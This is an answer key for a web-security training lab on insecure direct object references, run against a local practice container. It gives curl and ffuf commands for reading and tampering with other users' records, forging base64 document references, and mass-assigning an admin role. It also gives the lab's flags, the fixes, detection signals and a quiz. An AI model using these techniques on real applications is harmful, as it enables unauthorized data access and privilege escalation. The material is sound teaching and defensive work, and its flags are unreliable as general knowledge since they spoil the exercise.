# Answers: Insecure Direct Object References

Course: WEB-200 (Web Attacks with Kali Linux) · Module 12 · Level 200 (OSWA)

Full worked solutions for `lab/README.md`, against **Acme Teamspace** on `http://127.0.0.1:8080` — a
local container you own. Exact ids depend on registration order; the values below assume you register
`attacker1` first (account id **6**, note id **6**) and `attacker2` second (account id **7**, note id
**7**), on a freshly started container. A self-check quiz is at the end.

> Reminder: every command here targets only the lab container on `127.0.0.1`.

Bring the lab up first:

```bash
cd lab/ && docker compose up -d --build
```

We keep one cookie jar per account: `a.txt` for attacker1, `b.txt` for attacker2.

---

## Exercise 1 — Recon (TASK A)

**Methodology.** Register two accounts you control, each into its own cookie jar, and read what you
legitimately hold:

```bash
curl -s -c a.txt -d 'username=attacker1&password=pw' http://127.0.0.1:8080/register -o /dev/null
curl -s -c b.txt -d 'username=attacker2&password=pw' http://127.0.0.1:8080/register -o /dev/null

curl -s -b a.txt http://127.0.0.1:8080/api/me
# {"email":"attacker1@acme.example","id":6,"role":"user","username":"attacker1"}
curl -s -b b.txt http://127.0.0.1:8080/api/me
# {"email":"attacker2@acme.example","id":7,"role":"user","username":"attacker2"}
```

Read your dashboard (HTML) or just hit the objects you own. The identifier types the API exposes:

- **account id** — `GET /api/me` → `id` (6 and 7 for your two accounts).
- **note id** — your welcome notes are id **6** and **7** (`GET /api/notes/6`, `/api/notes/7`).
- **invoice id** — seeded in the **1001+** range (you will see these in Exercise 3).
- **document_ref** — a base64 token exposed inside each invoice JSON.

**The key observation:** your two accounts own note ids **6 and 7** — one apart. The id space is
**sequential and global**, so ids below yours (1–5, and the admin at 1000) belong to other users.
That one fact is the whole IDOR signal.

**Success:** identifier types listed (account id, note id, invoice id, `document_ref`); your two
accounts own adjacent note ids ⇒ sequential, shared id space ⇒ lower ids are other users'.

---

## Exercise 2 — Horizontal read (FLAG 1)

**Prove the missing check on your own data first.** As attacker1 (account 6), read attacker2's note
(id 7) — an object you do not own:

```bash
curl -s -b a.txt http://127.0.0.1:8080/api/notes/7
# {"body":"Welcome to Acme Teamspace, attacker2. This note is private.","id":7,"owner_id":7,...}
```

You are authenticated as owner 6 and the server returned owner 7's note. **That is the proof** — a
cross-account read on two accounts you control, with no ambiguity. Now pivot to a real victim (the
sequential scheme says id 1 is the first user):

```bash
curl -s -b a.txt http://127.0.0.1:8080/api/notes/1
# {"body":"Recovery codes for my account. FLAG1: IDOR-LAB{h0riz0ntal_n0te_read}",
#  "id":1,"owner_id":1,"title":"Password reset backup codes"}
```

**FLAG 1 = `IDOR-LAB{h0riz0ntal_n0te_read}`** (alice's private note, id 1).

**Reasoning / decision point.** The handler is `GET /api/notes/<id>`; it checks `login_required()`
(session valid) but never compares `note.owner_id` to the session user. A valid session plus any id
returns that id's object. The two-account proof is what you would put in a report: it demonstrates the
flaw entirely on your own accounts before you ever touch alice's data.

**Dead end worth knowing:** don't bother brute-forcing alice's *password* — IDOR needs no victim
credentials at all. The authentication is fine; the authorization is missing.

---

## Exercise 3 — Enumeration (FLAG 2)

You saw invoice ids are not 1-based. Enumerate the observed range and collect everything:

```bash
for i in $(seq 1001 1010); do
  echo -n "invoice $i: "
  curl -s -b a.txt http://127.0.0.1:8080/api/invoices/$i
  echo
done
```

```
invoice 1001: {"amount":4200,"client":"Northwind","document_ref":"ZG9jOjE","id":1001,"owner_id":1,...}
invoice 1002: {"amount":1800,"client":"Initech","document_ref":"ZG9jOjI","id":1002,"owner_id":2,...}
invoice 1003: {"amount":9100,"client":"Umbrella","document_ref":"ZG9jOjM","id":1003,"owner_id":3,
               "memo":"Do not share externally. FLAG2: IDOR-LAB{bulk_1nv01ce_enum}",...}
invoice 1004: {"amount":2500,"client":"Hooli","document_ref":"ZG9jOjQ","id":1004,"owner_id":4,...}
invoice 1005: {"amount":1200,"client":"Soylent","document_ref":"ZG9jOjU","id":1005,"owner_id":5,...}
invoice 1006: {"amount":600,"client":"Initech","document_ref":"ZG9jOjI","id":1006,"owner_id":2,...}
invoice 1007: {"error":"not found"}
```

**FLAG 2 = `IDOR-LAB{bulk_1nv01ce_enum}`** (invoice 1003, owner 3 / carol).

All six invoices (1001–1006) belong to accounts other than yours — a **bulk confidentiality breach**
from a single endpoint (client names, amounts, internal memos). The same job in Burp is **Intruder**
with a *Numbers* payload 1001–2000 on the id position; from the CLI:

```bash
ffuf -w <(seq 1001 2000) -u http://127.0.0.1:8080/api/invoices/FUZZ \
     -b "session=$(grep session a.txt | awk '{print $NF}')" -mc 200
```

**Decision point:** enumerate the range you *observe*, not an assumed `1..N`. Starting at 1 here
returns only `404`s and you would wrongly conclude there was nothing to find.

---

## Exercise 4 — Vertical escalation, broken function-level (FLAG 3)

Try the admin audit endpoint as an ordinary user:

```bash
curl -s -b a.txt http://127.0.0.1:8080/api/admin/audit
# {"flag":"IDOR-LAB{br0ken_funct10n_level}",
#  "log":["2026-11-02 alice logged in","2026-11-02 bob exported invoices",
#         "2026-11-03 admin rotated API tokens"]}
```

**FLAG 3 = `IDOR-LAB{br0ken_funct10n_level}`.**

**Reasoning.** `/api/admin/audit` performs only `login_required()` — it checks that you are
authenticated but **never checks `role == admin`**. This is *broken function-level access control*
(the function itself is unprotected), a sibling of object-level IDOR within OWASP A01. Contrast it
with Exercise 7's `/api/admin/users`, which *does* check the role.

**In your notes:** check present = authentication (login); check missing = authorization at the
function/role level.

---

## Exercise 5 — Encoded reference (FLAG 4)

From Exercise 3, each invoice carries a `document_ref` such as `ZG9jOjI`. Decode one you hold:

```bash
echo -n 'ZG9jOjI' | base64 -d ; echo
# doc:2
```

The "opaque" reference is just base64 of `doc:<n>`, and `<n>` is the same sequential id you have been
abusing all along. Enumerate / forge references. The confidential admin document is `doc:7`:

```bash
# forge references for doc:1 .. doc:9
for n in $(seq 1 9); do
  ref=$(printf 'doc:%d' "$n" | base64 | tr -d '=')
  echo -n "doc:$n ($ref): "
  curl -s -b a.txt "http://127.0.0.1:8080/api/documents/$ref"
  echo
done
```

```
doc:6 (ZG9jOjY): {"content":"Welcome to the admin console.","filename":"admin-welcome.pdf","owner_id":1000,...}
doc:7 (ZG9jOjc): {"content":"CONFIDENTIAL admin recovery kit. FLAG4: IDOR-LAB{0paqu3_ref_1s_n0t_authz}",
                  "filename":"admin-recovery.pdf","id":7,"owner_id":1000}
```

Or target it directly:

```bash
echo -n 'doc:7' | base64        # ZG9jOjc=   (the app accepts it with or without padding)
curl -s -b a.txt http://127.0.0.1:8080/api/documents/ZG9jOjc
```

**FLAG 4 = `IDOR-LAB{0paqu3_ref_1s_n0t_authz}`** (admin's `doc:7`).

**The lesson.** Base64 is **encoding, not encryption and not authorization** — reversible with one
command, and even if it were a true UUID the endpoint still never checks ownership. The
decode → modify → re-encode step (`ZG9jOjI` → `doc:2` → `doc:7` → `ZG9jOjc`) is the whole exploit.

**Dead end worth knowing:** treating the token as "random/unguessable" and giving up. Always try to
decode it first (base64, hex, URL-encoding; Burp Decoder / CyberChef).

---

## Exercise 6 — Write-side IDOR (TASK B)

The note endpoint also accepts `POST` and updates by id with no ownership check. As attacker2, tamper
with alice's note (id 1):

```bash
curl -s -b b.txt -H 'Content-Type: application/json' \
     -d '{"body":"TAMPERED-BY-attacker2"}' \
     http://127.0.0.1:8080/api/notes/1
# {"body":"TAMPERED-BY-attacker2","id":1,"owner_id":1,"title":"Password reset backup codes"}

# confirm the write stuck, from a different session:
curl -s -b a.txt http://127.0.0.1:8080/api/notes/1
# {"body":"TAMPERED-BY-attacker2","id":1,"owner_id":1,...}
```

**Success:** the read-back shows your marker on `owner_id` 1 — you modified an object you do not own.

**Reasoning.** Read IDOR breaches confidentiality; write IDOR breaches **integrity**. In a real app
this is overwriting balances, flipping `is_paid`, reassigning ownership, or `DELETE`-ing another
user's record. Always test the unsafe verbs, not just `GET`. (Restart the container to restore alice's
note: `docker compose restart`.)

---

## Exercise 7 — Chain: self-escalation via mass assignment (FLAG 5)

The guarded endpoint refuses you — correctly:

```bash
curl -s -b a.txt http://127.0.0.1:8080/api/admin/users
# {"error":"forbidden"}        (HTTP 403 — this endpoint DOES check role == admin)
```

Do not attack that check. Attack the **profile-update** endpoint, which blindly copies caller JSON
onto your account — including `role` (mass assignment):

```bash
curl -s -b a.txt -H 'Content-Type: application/json' \
     -d '{"role":"admin"}' http://127.0.0.1:8080/api/account
# {"email":"attacker1@acme.example","id":6,"role":"admin","username":"attacker1"}
```

Now return to the guarded endpoint — your session's role is `admin`:

```bash
curl -s -b a.txt http://127.0.0.1:8080/api/admin/users
# {"flag":"IDOR-LAB{mass_ass1gn_t0_adm1n}","users":[ ...all accounts incl admin(1000)... ]}
```

**FLAG 5 = `IDOR-LAB{mass_ass1gn_t0_adm1n}`.**

**Why a correctly-guarded endpoint fell.** `/api/admin/users` enforced `role == admin` faithfully —
but access control is only as strong as the weakest *write* path into the attributes it trusts. The
update endpoint let you set a trust-bearing field (`role`) you should never control, so you satisfied
the check legitimately. Fix: allowlist updatable fields (`email` only) and exclude
`role`/`owner_id`/`is_admin`; role changes must go through a separate, privileged, authorized path.

(Restore with `docker compose restart`.)

---

## Teardown

```bash
cd lab/ && docker compose down && docker image rm idor-lab-teamspace:1.0
```

---

## Self-check quiz

1. In one sentence, what single check is missing in a classic IDOR, and which OWASP Top 10 (2021)
   category does IDOR fall under?
2. The lab required you to log in before every object request succeeded. Why does that **not** mean
   the objects are access-controlled? Name the two distinct questions a protected request must
   answer.
3. Distinguish **horizontal** from **vertical** privilege escalation, and give the lab exercise that
   demonstrates each.
4. Why is "the id is a UUID / a base64 token, so it's safe" a flawed argument? Give two ways an
   attacker still wins against unpredictable references.
5. Exercise 3's invoices started at id 1001. What mistake does a tester make who assumes ids start at
   1, and what is the correct habit?
6. You can read `GET /api/notes/1` for another user. Why must you also test
   `POST`/`PUT`/`PATCH`/`DELETE` on that id, and what class of impact does the write side represent?
7. `/api/admin/audit` and `/api/admin/users` are both "admin" endpoints, yet one is exploitable
   directly and the other returns `403`. Explain the difference in their access checks, and how you
   defeated the second one anyway.
8. Describe the **two-account methodology** and explain why it produces a cleaner, safer finding than
   poking at a single account.
9. Give the single most important server-side fix for the note endpoint, written as (pseudo-)SQL or a
   one-line check, and explain why an "indirect reference map" is defence-in-depth rather than the
   fix.
10. List three log/anomaly signals that would flag the enumeration you performed in Exercise 3, and
    say which one catches the *successful* IDOR that HTTP status codes alone would miss.

### Answers

1. The missing check is **object-level authorization** — verifying the authenticated user is allowed
   to act on *that specific object*. IDOR falls under **A01:2021 Broken Access Control** (API Top 10:
   BOLA, API1:2023).
2. Logging in answers **authentication** ("who are you?"); it says nothing about **authorization**
   ("may you touch *this* object?"). The vulnerable app checks the first and omits the second, so any
   valid session can request any id.
3. **Horizontal** = accessing another user's objects at the *same* privilege level (Exercise 2: read
   another user's note; Exercise 6: write it). **Vertical** = gaining higher privilege — reaching an
   admin-only function or escalating your own role (Exercise 4: admin audit; Exercise 7: mass-assign
   to admin).
4. Unpredictability resists *discovery*, not *access*: (a) the reference is often **reversible or
   leaked** — base64/hex decodes trivially (lab: `ZG9jOjc` → `doc:7`), and real UUIDs leak in other
   API responses, emails, `Referer` headers, and logs; (b) **the ownership check is still missing**,
   so once you hold any valid reference (forged or harvested) the server hands over the object.
5. Assuming `1..N` returns only `404`s here and the tester wrongly concludes there is nothing to
   enumerate. Correct habit: enumerate the range you **observe in real traffic** (and watch for gaps
   and non-sequential ids, like the admin at 1000).
6. The read handler and the write handler are *different code paths*; the write path can be just as
   unprotected (it is, in the lab). Testing only `GET` misses half the vulnerability. Write-side IDOR
   is an **integrity** impact (modify/overwrite/delete another user's data), often more damaging than
   the read-side confidentiality breach.
7. `/api/admin/audit` only checks `login_required()` (authentication) and **omits the role check** —
   broken function-level access control, exploitable by any logged-in user. `/api/admin/users`
   correctly checks `role == admin` and returns `403`. You defeated it not by breaking that check but
   by exploiting a *different* flaw — the profile-update endpoint mass-assigned the `role` field, so
   you set your own role to `admin` and then passed the check legitimately.
8. Create two accounts you fully control (A and B), capture a request for one of A's objects, then
   **replay it with B's id (and vice-versa)**. A `200` across that boundary proves the missing check
   unambiguously, because you own both sides and can verify the returned data. It is safer and
   cleaner than a single account: you demonstrate the flaw entirely on your own data before touching
   any real victim's objects, removing both the "is this `200` just my own data?" ambiguity and the
   risk/impropriety of reading third-party data.
9. Scope the lookup to the caller and verify ownership, e.g.
   `SELECT * FROM notes WHERE id = :id AND owner_id = :session_user` (empty result ⇒ `404`/`403`), or
   inline: `if note.owner_id != session.user_id: abort(403)` — run on **every** request before acting.
   An indirect reference map (exposing per-user handles that resolve server-side to the user's own
   object ids) reduces leakage and enumeration but still relies on the server resolving against *this*
   user; it is defence-in-depth, not a substitute for the ownership check.
10. Any three of: a **burst of sequential/monotonic object ids** from one session (the Intruder/`ffuf`
    fingerprint); a **spike in `403`/`404` on object routes** from a single principal/IP (sweeping for
    valid ids); **repeated decode-and-tamper on the document ref**; and a high **cross-owner access
    ratio** — a session returning many `200`s for objects it does not own. The **cross-owner access
    ratio** is the one that catches the *successful* IDOR, because every such response is a
    legitimate-looking `200` that status-code monitoring alone never flags.
